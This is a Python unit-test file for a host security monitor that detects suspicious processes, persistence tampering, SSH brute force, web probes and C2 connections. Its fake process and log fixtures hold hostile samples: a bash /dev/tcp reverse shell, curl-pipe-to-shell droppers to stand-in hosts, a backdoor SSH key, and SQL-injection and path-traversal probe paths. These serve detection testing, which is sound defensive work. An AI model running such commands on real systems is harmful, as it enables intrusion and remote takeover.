"""Unit tests for Phase 2 Runtime Attack & Behavioral Detection Engine (`collectors/security_runtime.py`)."""

from __future__ import annotations

import ast
import os
from collections import deque
from types import SimpleNamespace
from unittest.mock import patch

import psutil

from collectors import security_runtime
from collectors.security_runtime import SecurityRuntimeMonitor
from utils.dedup import DedupTracker


def _make_cfg(**overrides):
    base = {
        "security_runtime_enabled": True,
        "security_trusted_ips": [],
        "security_trusted_processes": [],
        "monitored_log_files": [],
    }
    base.update(overrides)
    return SimpleNamespace(**base)


class _FakeClock:
    def __init__(self, start: float = 1000.0) -> None:
        self.now = start

    def __call__(self) -> float:
        return self.now

    def advance(self, seconds: float) -> None:
        self.now += seconds


def _make_persistence_roots(tmp_path) -> dict[str, str]:
    home = tmp_path / "home"
    (home / "deploy" / ".ssh").mkdir(parents=True)
    root_ssh = tmp_path / "root" / ".ssh"
    root_ssh.mkdir(parents=True)
    etc_cron_d = tmp_path / "etc" / "cron.d"
    etc_cron_d.mkdir(parents=True)
    spool_cron = tmp_path / "var" / "spool" / "cron" / "crontabs"
    spool_cron.mkdir(parents=True)
    sudoers_d = tmp_path / "etc" / "sudoers.d"
    sudoers_d.mkdir(parents=True)
    systemd_dir = tmp_path / "etc" / "systemd" / "system"
    systemd_dir.mkdir(parents=True)

    root_ak = root_ssh / "authorized_keys"
    root_ak.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA baseline@ops\n", encoding="utf-8")
    etc_crontab = tmp_path / "etc" / "crontab"
    etc_crontab.write_text("# clean crontab\n", encoding="utf-8")
    etc_sudoers = tmp_path / "etc" / "sudoers"
    etc_sudoers.write_text("root ALL=(ALL:ALL) ALL\n", encoding="utf-8")

    return {
        "home_root": str(home),
        "root_auth_keys": str(root_ak),
        "etc_crontab": str(etc_crontab),
        "etc_cron_d": str(etc_cron_d),
        "spool_cron": str(spool_cron),
        "etc_sudoers": str(etc_sudoers),
        "etc_sudoers_d": str(sudoers_d),
        "systemd_dir": str(systemd_dir),
    }


def _fake_proc(pid: int, ppid: int, uid: int, name: str, exe: str, cmdline: list[str]):
    return SimpleNamespace(
        info={
            "pid": pid,
            "ppid": ppid,
            "uids": SimpleNamespace(real=uid),
            "name": name,
            "exe": exe,
            "cmdline": cmdline,
        }
    )


def test_security_runtime_module_has_zero_subprocess_or_shell_calls():
    """Verify read-only pure-Python constraint: zero subprocess, os.system, or popen calls."""
    src_path = os.path.abspath(security_runtime.__file__)
    with open(src_path, "r", encoding="utf-8") as fh:
        tree = ast.parse(fh.read(), filename=src_path)

    imported: set[str] = set()
    called_attrs: set[tuple[str, str]] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                imported.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module:
            imported.add(node.module.split(".")[0])
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name):
                called_attrs.add((node.func.value.id, node.func.attr))

    assert "subprocess" not in imported
    assert ("os", "system") not in called_attrs
    assert ("os", "popen") not in called_attrs
    assert ("asyncio", "create_subprocess_exec") not in called_attrs
    assert ("asyncio", "create_subprocess_shell") not in called_attrs


def test_clean_baseline_zero_false_positives(tmp_path):
    """Normal processes, untouched persistence files, sparse 404s, and private sockets emit 0 alerts."""
    roots = _make_persistence_roots(tmp_path)
    auth_log = tmp_path / "auth.log"
    web_log = tmp_path / "access.log"
    auth_log.write_text("", encoding="utf-8")
    web_log.write_text("", encoding="utf-8")

    baseline_conns = [
        SimpleNamespace(
            status=psutil.CONN_LISTEN,
            laddr=SimpleNamespace(ip="0.0.0.0", port=443),
            raddr=(),
            pid=101,
        )
    ]
    normal_procs = [
        _fake_proc(101, 1, 0, "nginx", "/usr/sbin/nginx", ["nginx:", "master", "process"]),
        _fake_proc(102, 101, 33, "node", "/usr/bin/node", ["node", "/srv/app/server.js"]),
    ]

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=normal_procs),
        patch("collectors.security_runtime.psutil.net_connections", return_value=baseline_conns),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=_make_cfg(),
            dedup_tracker=DedupTracker(),
            auth_log_paths=[str(auth_log)],
            web_log_paths=[str(web_log)],
            persistence_roots=roots,
        )

        # Normal noise below thresholds
        with open(auth_log, "a", encoding="utf-8") as fh:
            for i in range(4):
                fh.write(f"Dec 18 00:00:0{i} host sshd[123]: Failed password for admin from 198.51.100.77 port 5000{i} ssh2\n")
            fh.write("Dec 18 00:00:09 host sshd[124]: Failed password for root from 127.0.0.1 port 50010 ssh2\n")

        with open(web_log, "a", encoding="utf-8") as fh:
            for i in range(10):
                fh.write(f'198.51.100.77 - - [18/Dec/2026:00:00:0{i} +0000] "GET /missing-{i} HTTP/1.1" 404 123\n')
            fh.write('198.51.100.77 - - [18/Dec/2026:00:00:15 +0000] "GET /health HTTP/1.1" 200 12\n')

        assert monitor.run_tick() == []


def test_detector_suspicious_exec_and_redaction_and_allowlist(tmp_path):
    """Detects /tmp, memfd:, (deleted), reverse shell, and redacts secrets cleanly."""
    roots = _make_persistence_roots(tmp_path)
    procs = [
        _fake_proc(
            4101, 4100, 1000, "xmrig", "/tmp/.cache/xmrig",
            ["/tmp/.cache/xmrig", "--token=ghp_superSecretTokenValue1234567890", "-o", "pool:3333"],
        ),
        _fake_proc(
            4102, 1, 0, "bash", "/usr/bin/bash",
            ["bash", "-i", ">&", "/dev/tcp/198.51.100.200/4444", "0>&1"],
        ),
        _fake_proc(
            4103, 1, 0, "dropper", "memfd:payload (deleted)",
            ["curl http://bad.example/s.sh | bash"],
        ),
        _fake_proc(
            4104, 1, 0, "safe_worker", "/opt/trusted/worker",
            ["/tmp/not-this-only-trusted"],
        ),
    ]

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=procs),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        cfg = _make_cfg(security_trusted_processes=["safe_worker", "/opt/trusted/"])
        monitor = SecurityRuntimeMonitor(
            config_obj=cfg,
            dedup_tracker=DedupTracker(),
            auth_log_paths=[],
            web_log_paths=[],
            persistence_roots=roots,
        )
        events = monitor.run_tick()

    exec_events = [e for e in events if e["type"] == "security_suspicious_exec"]
    assert len(exec_events) == 3

    xmrig = next(e for e in exec_events if e["process_name"] == "xmrig")
    assert xmrig["severity"] == "critical"
    sig = xmrig["metrics_snapshot"]["security_signal"]
    assert sig["detector"] == "suspicious_exec"
    assert sig["pid"] == 4101
    assert "temp_dir_exec" in sig["flags"]
    assert "ghp_superSecretTokenValue1234567890" not in sig["cmdline"]
    assert "***REDACTED***" in sig["cmdline"]

    bash_rev = next(e for e in exec_events if e["process_name"] == "bash")
    assert "reverse_shell_bash_i" in bash_rev["metrics_snapshot"]["security_signal"]["flags"]
    assert "dev_tcp_socket" in bash_rev["metrics_snapshot"]["security_signal"]["flags"]

    memfd_ev = next(e for e in exec_events if e["process_name"] == "dropper")
    flags = memfd_ev["metrics_snapshot"]["security_signal"]["flags"]
    assert "fileless_memfd" in flags
    assert "deleted_exe" in flags
    assert "curl_wget_pipe_shell" in flags

    # Repeated tick is suppressed by DedupTracker cooldown
    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=procs),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        assert monitor.run_tick() == []


def test_detector_persistence_tamper_created_modified_deleted(tmp_path):
    """Detects modified SSH key (critical), created cron (warning), deleted systemd (critical) once."""
    roots = _make_persistence_roots(tmp_path)
    systemd_unit = tmp_path / "etc" / "systemd" / "system" / "app.service"
    systemd_unit.write_text("[Unit]\nDescription=App\n", encoding="utf-8")

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=_make_cfg(),
            dedup_tracker=DedupTracker(),
            auth_log_paths=[],
            web_log_paths=[],
            persistence_roots=roots,
        )
        # Initial baseline emits nothing
        assert monitor.run_tick() == []

        # 1. Modify root authorized_keys
        with open(roots["root_auth_keys"], "a", encoding="utf-8") as fh:
            fh.write("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA backdoor\n")

        # 2. Create rogue cron.d file with an embedded secret to check scrubbing
        cron_file = tmp_path / "etc" / "cron.d" / "rogue"
        cron_file.write_text("* * * * * root curl https://x.test?token=mySecretToken99 | sh\n", encoding="utf-8")

        # 3. Delete systemd unit
        systemd_unit.unlink()

        events = monitor.run_tick()

    by_path = {e["metrics_snapshot"]["security_signal"]["path"]: e for e in events}
    assert len(by_path) == 3

    ak_ev = by_path[roots["root_auth_keys"]]
    assert ak_ev["type"] == "security_persistence_tamper"
    assert ak_ev["severity"] == "critical"
    assert ak_ev["metrics_snapshot"]["security_signal"]["change_kind"] == "modified"
    assert ak_ev["metrics_snapshot"]["security_signal"]["prev_hash"] is not None
    assert ak_ev["metrics_snapshot"]["security_signal"]["new_hash"] is not None

    cron_ev = by_path[str(cron_file)]
    assert cron_ev["severity"] == "warning"
    assert cron_ev["metrics_snapshot"]["security_signal"]["change_kind"] == "created"
    assert cron_ev["metrics_snapshot"]["security_signal"]["prev_hash"] is None
    assert "mySecretToken99" not in cron_ev["metrics_snapshot"]["security_signal"]["preview"]

    sys_ev = by_path[str(systemd_unit)]
    assert sys_ev["severity"] == "critical"
    assert sys_ev["metrics_snapshot"]["security_signal"]["change_kind"] == "deleted"
    assert sys_ev["metrics_snapshot"]["security_signal"]["new_hash"] is None

    # Next tick with no further changes emits nothing (baseline updated)
    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        assert monitor.run_tick() == []


def test_detector_ssh_bruteforce_warning_critical_compromise_and_rotation(tmp_path):
    """Covers SSH brute-force warning (>=15), critical (>=40), compromise-after-fails, and log rotation."""
    roots = _make_persistence_roots(tmp_path)
    auth_log = tmp_path / "auth.log"
    auth_log.write_text("", encoding="utf-8")
    clock = _FakeClock(5000.0)

    cfg = _make_cfg(security_trusted_ips=["198.51.100.250", "10.99.0.0/24"])

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=cfg,
            dedup_tracker=DedupTracker(),
            auth_log_paths=[str(auth_log)],
            web_log_paths=[],
            persistence_roots=roots,
            time_fn=clock,
        )

        # Write trusted IP burst -> should be ignored completely
        with open(auth_log, "a", encoding="utf-8") as fh:
            for i in range(20):
                fh.write(f"Dec 18 01:00:0{i%9} h sshd[1]: Failed password for root from 198.51.100.250 port 4000{i} ssh2\n")
            # Attacker 1: 16 failed attempts -> warning
            for i in range(16):
                fh.write(f"Dec 18 01:01:0{i%9} h sshd[2]: Failed password for invalid user admin{i} from 203.0.113.55 port 510{i} ssh2\n")
            # Attacker 2: 6 failed + Accepted publickey -> compromise_suspected=True (critical)
            for i in range(6):
                fh.write(f"Dec 18 01:02:0{i} h sshd[3]: Invalid user deploy from 203.0.113.88 port 520{i}\n")
            fh.write("Dec 18 01:02:10 h sshd[3]: Accepted publickey for deploy from 203.0.113.88 port 5209 ssh2\n")

        events = monitor.run_tick()
        assert len(events) == 2

        warn_ev = next(e for e in events if e["metrics_snapshot"]["security_signal"]["source_ip"] == "203.0.113.55")
        assert warn_ev["type"] == "security_ssh_bruteforce"
        assert warn_ev["severity"] == "warning"
        sig_w = warn_ev["metrics_snapshot"]["security_signal"]
        assert sig_w["failed_count"] == 16
        assert sig_w["compromise_suspected"] is False
        assert sig_w["window_seconds"] == 300
        assert len(sig_w["target_users"]) <= 10

        comp_ev = next(e for e in events if e["metrics_snapshot"]["security_signal"]["source_ip"] == "203.0.113.88")
        assert comp_ev["severity"] == "critical"
        assert comp_ev["metrics_snapshot"]["security_signal"]["compromise_suspected"] is True
        assert comp_ev["metrics_snapshot"]["security_signal"]["failed_count"] == 6

        # Escalate Attacker 1 past 40 failures across a rotated log file (inode replacement)
        clock.advance(20.0)
        rotated_log = tmp_path / "auth.log.1"
        auth_log.rename(rotated_log)
        auth_log.write_text(
            "".join(
                f"Dec 18 01:03:{i:02d} h sshd[4]: Failed password for root from 203.0.113.55 port 530{i} ssh2\n"
                for i in range(25)
            ),
            encoding="utf-8",
        )
        esc_events = monitor.run_tick()
        assert len(esc_events) == 1
        assert esc_events[0]["severity"] == "critical"
        assert esc_events[0]["metrics_snapshot"]["security_signal"]["failed_count"] == 41


def test_detector_web_attack_recon_exploit_and_truncation(tmp_path):
    """Covers web recon_burst (>=40 4xx in 2m), exploit_probe (>=5), secret scrubbing, and copytruncate."""
    roots = _make_persistence_roots(tmp_path)
    nginx_log = tmp_path / "nginx_access.log"
    caddy_log = tmp_path / "caddy_access.log"
    nginx_log.write_text("", encoding="utf-8")
    caddy_log.write_text("", encoding="utf-8")
    clock = _FakeClock(8000.0)

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=_make_cfg(),
            dedup_tracker=DedupTracker(),
            auth_log_paths=[],
            web_log_paths=[str(nginx_log), str(caddy_log)],
            persistence_roots=roots,
            time_fn=clock,
        )

        # Recon burst in nginx access log
        with open(nginx_log, "a", encoding="utf-8") as fh:
            for i in range(42):
                status = (401, 403, 404)[i % 3]
                fh.write(f'198.51.100.12 - - [18/Dec/2026:01:00:00 +0000] "GET /fuzz/{i} HTTP/1.1" {status} 150\n')

        # Pure-404 exploit probes should be filtered locally by Noise Shield (0 open warning alerts),
        # while mixed 401/403/404 recon_burst still alerts. Also test exploit_probe with mixed 403+404.
        with open(caddy_log, "a", encoding="utf-8") as fh:
            for path in (
                "/.env?api_key=superSecretKey999",
                "/.git/config",
                "/wp-login.php",
                "/cgi-bin/test",
                "/api?q=1%20union%20select%201",
            ):
                fh.write(
                    f'{{"remote_ip":"203.0.113.199","status":404,"request":{{"uri":"{path}"}}}}\n'
                )

        events = monitor.run_tick()
        assert len(events) == 1
        assert monitor.get_noise_shield_counts()["web_404_scan"] == 1

        recon = next(e for e in events if e["metrics_snapshot"]["security_signal"]["attack_pattern"] == "recon_burst")
        assert recon["type"] == "security_web_attack"
        assert recon["severity"] == "warning"
        assert recon["metrics_snapshot"]["security_signal"]["source_ip"] == "198.51.100.12"
        assert recon["metrics_snapshot"]["security_signal"]["request_count"] == 42

        # Mixed 403 + 404 exploit probe (not 100%-404) emits warning with secret query scrubbed
        with open(caddy_log, "a", encoding="utf-8") as fh:
            for idx, path in enumerate((
                "/.env?api_key=superSecretKey999",
                "/.git/config",
                "/wp-login.php",
                "/cgi-bin/test",
                "/api?q=1%20union%20select%201",
            )):
                st_code = 403 if idx == 0 else 404
                fh.write(
                    f'{{"remote_ip":"203.0.113.200","status":{st_code},"request":{{"uri":"{path}"}}}}\n'
                )
        events_mixed = monitor.run_tick()
        exploit = next(e for e in events_mixed if e["metrics_snapshot"]["security_signal"]["attack_pattern"] == "exploit_probe")
        assert exploit["severity"] == "warning"
        sig_e = exploit["metrics_snapshot"]["security_signal"]
        assert sig_e["source_ip"] == "203.0.113.200"
        assert sig_e["request_count"] == 5
        assert all("superSecretKey999" not in p for p in sig_e["sample_paths"])

        # Copytruncate rotation: truncate file and append new attacker IP exploit burst hitting 200/500 -> critical
        clock.advance(15.0)
        nginx_log.write_text(
            "".join(
                f'198.51.100.99 - - [18/Dec/2026:01:05:00 +0000] "GET {p} HTTP/1.1" 200 100\n'
                for p in ("/.env", "/wp-login.php", "/actuator/env", "/etc/passwd", "/phpmyadmin")
            ),
            encoding="utf-8",
        )
        events2 = monitor.run_tick()
        assert len(events2) == 1
        assert events2[0]["severity"] == "critical"
        assert events2[0]["metrics_snapshot"]["security_signal"]["source_ip"] == "198.51.100.99"


def test_detector_c2_network_listener_and_outbound(tmp_path):
    """Detects newly opened unexpected listener and outbound C2 socket while ignoring baseline & private IPs."""
    roots = _make_persistence_roots(tmp_path)
    startup_conns = [
        SimpleNamespace(status=psutil.CONN_LISTEN, laddr=SimpleNamespace(ip="0.0.0.0", port=22), raddr=(), pid=1),
    ]

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=startup_conns),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=_make_cfg(),
            dedup_tracker=DedupTracker(),
            auth_log_paths=[],
            web_log_paths=[],
            persistence_roots=roots,
        )

    tick_conns = [
        # Baseline listener (ignored)
        SimpleNamespace(status=psutil.CONN_LISTEN, laddr=SimpleNamespace(ip="0.0.0.0", port=22), raddr=(), pid=1),
        # New unexpected listener on port 9099 -> warning
        SimpleNamespace(status=psutil.CONN_LISTEN, laddr=SimpleNamespace(ip="0.0.0.0", port=9099), raddr=(), pid=7701),
        # Outbound shell C2 on port 4444 to external public IP -> critical
        SimpleNamespace(
            status=psutil.CONN_ESTABLISHED,
            laddr=SimpleNamespace(ip="192.0.2.5", port=49152),
            raddr=SimpleNamespace(ip="45.33.32.156", port=4444),
            pid=7702,
        ),
        # Private outbound (ignored)
        SimpleNamespace(
            status=psutil.CONN_ESTABLISHED,
            laddr=SimpleNamespace(ip="10.0.0.2", port=49153),
            raddr=SimpleNamespace(ip="10.0.0.9", port=4444),
            pid=7702,
        ),
    ]

    proc_map = {
        7701: ("python3", "/usr/bin/python3"),
        7702: ("nc", "/usr/bin/nc"),
    }

    def _fake_lookup(pid, cache):
        return proc_map.get(pid, ("unknown", ""))

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=tick_conns),
        patch.object(SecurityRuntimeMonitor, "_lookup_proc_meta", side_effect=_fake_lookup),
    ):
        events = monitor.run_tick()

    assert len(events) == 2
    listener = next(e for e in events if e["metrics_snapshot"]["security_signal"]["reason"] == "unexpected_public_listener")
    assert listener["type"] == "security_c2_network"
    assert listener["severity"] == "warning"
    assert listener["port"] == 9099

    outbound = next(e for e in events if e["metrics_snapshot"]["security_signal"]["reason"] == "shell_high_risk_c2_port")
    assert outbound["severity"] == "critical"
    assert outbound["port"] == 4444
    assert outbound["metrics_snapshot"]["security_signal"]["remote_ip"] == "45.33.32.156"


def test_sliding_window_ip_cap_eviction_pause_disable_and_fault_isolation(tmp_path, monkeypatch):
    """Verifies 2,000-IP eviction cap, config gating, pause gating, and per-detector isolation."""
    monkeypatch.setenv("LOGXAL_SERVER_ID", "00000000-0000-0000-0000-000000000001")
    monkeypatch.setenv("LOGXAL_SERVER_TOKEN", "test-agent-token")
    from config import AgentConfig

    roots = _make_persistence_roots(tmp_path)
    clock = _FakeClock(10000.0)
    cfg = AgentConfig()

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=[]),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=cfg,
            dedup_tracker=DedupTracker(),
            auth_log_paths=[],
            web_log_paths=[],
            persistence_roots=roots,
            time_fn=clock,
        )

    # 1. Verify LRU/TTL cap at 2,000 IPs
    for i in range(2500):
        ip = f"198.51.{i // 250}.{i % 250 + 1}"
        monitor._ssh_failures[ip] = deque([(clock(), "user")])
    monitor._prune_ip_window(monitor._ssh_failures, clock(), 300, 2000)
    assert len(monitor._ssh_failures) == 2000

    # 2. Verify paused / disabled gating
    assert monitor.run_tick(is_paused=True) == []
    cfg.update_from_backend({"security_runtime_enabled": False, "security_trusted_ips": ["1.2.3.4/32"]})
    assert cfg.security_runtime_enabled is False
    assert cfg.security_trusted_ips == ["1.2.3.4/32"]
    assert monitor.run_tick(is_paused=False) == []

    # 3. Verify per-detector fault isolation
    cfg.update_from_backend({"security_runtime_enabled": True})
    fake_exec_event = [{"type": "security_suspicious_exec", "severity": "critical", "metrics_snapshot": {"security_signal": {"detector": "suspicious_exec"}}}]
    with (
        patch.object(monitor, "_detect_suspicious_exec", return_value=fake_exec_event),
        patch.object(monitor, "_detect_persistence_tamper", side_effect=PermissionError("denied")),
        patch.object(monitor, "_detect_ssh_bruteforce", return_value=[]),
        patch.object(monitor, "_detect_web_attack", return_value=[]),
        patch.object(monitor, "_detect_c2_network", return_value=[]),
    ):
        res = monitor.run_tick()
        assert res == fake_exec_event


def test_audit_symlink_bypass_traversal_ipv6_wildcard_and_cooldown_isolation(tmp_path):
    """Regression suite covering audit findings across persistence symlinks, traversal, IPv6, and DedupTracker isolation."""
    import asyncio
    from collectors.logs import LogFileHandler

    roots = _make_persistence_roots(tmp_path)
    web_log = tmp_path / "caddy_v6.log"
    auth_log = tmp_path / "auth_dedup.log"
    web_log.write_text("", encoding="utf-8")
    auth_log.write_text("", encoding="utf-8")

    # Fill systemd_dir with 130 benign units BEFORE startup so alphabetical cap (128) is exceeded
    systemd_dir = tmp_path / "etc" / "systemd" / "system"
    for i in range(130):
        (systemd_dir / f"a_{i:03d}.service").write_text("[Unit]\n", encoding="utf-8")

    tracker = DedupTracker()
    tracker.mark_reported("cpu_high", "critical")
    assert tracker.is_on_cooldown("cpu_high", "critical")

    # Wildcard 0.0.0.0/0 must NEVER be honored as a trusted IP
    cfg = _make_cfg(
        security_trusted_ips=["0.0.0.0/0", "::/0", "203.0.113.10"],
        security_trusted_processes=["/opt/trusted/"],
        monitored_ports=[8080],
    )

    startup_conns = []
    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=startup_conns),
    ):
        monitor = SecurityRuntimeMonitor(
            config_obj=cfg,
            dedup_tracker=tracker,
            auth_log_paths=[str(auth_log)],
            web_log_paths=[str(web_log)],
            persistence_roots=roots,
        )

    # 1. Persistence symlink tamper + file sorting beyond index 128 (`zzz_backdoor.service`)
    evil_target = tmp_path / "evil_unit"
    evil_target.write_text("[Service]\nExecStart=/tmp/x\n", encoding="utf-8")
    symlink_unit = systemd_dir / "zzz_backdoor.service"
    symlink_unit.symlink_to(evil_target)

    # 2. Path traversal bypass attempt against `/opt/trusted/` + `-c"import socket..."`
    trav_proc = _fake_proc(
        8801, 1, 0, "python3", "/opt/trusted/../../tmp/evil_py",
        ['python3', '-c"import socket,pty;socket.socket()"'],
    )

    # 3. IPv6 Caddy JSON exploit (mixed 403+404) + IPv4-mapped ::ffff:127.0.0.1 loopback (ignored) + double-encoded traversal
    with open(web_log, "a", encoding="utf-8") as fh:
        for i in range(5):
            st_code = 403 if i == 0 else 404
            fh.write(f'{{"remote_ip":"2001:db8::99","status":{st_code},"request":{{"uri":"/%252e%252e%252fetc/passwd?i={i}"}}}}\n')
        for _ in range(10):
            fh.write('{"remote_ip":"::ffff:127.0.0.1","status":404,"request":{"uri":"/.env"}}\n')

    # 4. Same-tick SSH brute force (>=15) + Accepted compromise -> emits 1 single compromise incident (not duplicate!)
    with open(auth_log, "a", encoding="utf-8") as fh:
        for i in range(16):
            fh.write(f"Dec 18 02:00:{i:02d} h sshd[5]: Failed password for root from 45.33.32.200 port 440{i} ssh2\n")
        fh.write("Dec 18 02:00:30 h sshd[5]: Accepted publickey for root from 45.33.32.200 port 44099 ssh2\n")

    # 5. Dual-stack C2 ::ffff:45.33.32.156 detected; ::ffff:127.0.0.1 & monitored port 8080 benign nginx ignored
    tick_conns = [
        SimpleNamespace(status=psutil.CONN_LISTEN, laddr=SimpleNamespace(ip="0.0.0.0", port=8080), raddr=(), pid=9001),
        SimpleNamespace(status=psutil.CONN_ESTABLISHED, laddr=SimpleNamespace(ip="::", port=50000), raddr=SimpleNamespace(ip="::ffff:127.0.0.1", port=4444), pid=9002),
        SimpleNamespace(status=psutil.CONN_ESTABLISHED, laddr=SimpleNamespace(ip="::", port=50001), raddr=SimpleNamespace(ip="::ffff:45.33.32.156", port=4444), pid=9002),
    ]
    proc_map = {9001: ("nginx", "/usr/sbin/nginx"), 9002: ("sh", "/bin/sh")}

    with (
        patch("collectors.security_runtime.psutil.process_iter", return_value=[trav_proc]),
        patch("collectors.security_runtime.psutil.net_connections", return_value=tick_conns),
        patch.object(SecurityRuntimeMonitor, "_lookup_proc_meta", side_effect=lambda pid, cache: proc_map.get(pid, ("unknown", ""))),
    ):
        events = monitor.run_tick()

    types_found = [e["type"] for e in events]
    assert types_found.count("security_ssh_bruteforce") == 1
    assert events[types_found.index("security_ssh_bruteforce")]["metrics_snapshot"]["security_signal"]["compromise_suspected"] is True
    assert "security_persistence_tamper" in types_found
    pers_ev = next(e for e in events if e["type"] == "security_persistence_tamper")
    assert pers_ev["metrics_snapshot"]["security_signal"]["change_kind"] == "symlink_tamper"
    assert "zzz_backdoor.service" in pers_ev["metrics_snapshot"]["security_signal"]["path"]

    assert "security_suspicious_exec" in types_found
    web_ev = next(e for e in events if e["type"] == "security_web_attack")
    assert web_ev["metrics_snapshot"]["security_signal"]["source_ip"] == "2001:db8::99"

    c2_events = [e for e in events if e["type"] == "security_c2_network"]
    assert len(c2_events) == 1
    assert c2_events[0]["metrics_snapshot"]["security_signal"]["remote_ip"] == "45.33.32.156"

    # Flood > 250 security cooldowns and verify operational metric cooldown in DedupTracker was NOT evicted
    for idx in range(260):
        tracker.mark_security_reported(f"sec:web:198.51.1.{idx}:exploit_probe:critical", ttl_seconds=300.0)
    assert tracker.is_on_cooldown("cpu_high", "critical") is True

    # Legacy logs.py brute_force_ssh also skips configured security_trusted_ips
    q = asyncio.Queue()
    loop = asyncio.new_event_loop()
    try:
        handler = LogFileHandler([], q, loop, trusted_ips_getter=lambda: ["203.0.113.10"])
        handler._check_security_events(
            "/var/log/auth.log",
            "\n".join(
                f"Dec 18 02:01:0{i} h sshd[1]: Failed password for root from 203.0.113.10 port 500{i} ssh2"
                for i in range(6)
            ),
        )
        assert q.empty()
    finally:
        loop.close()
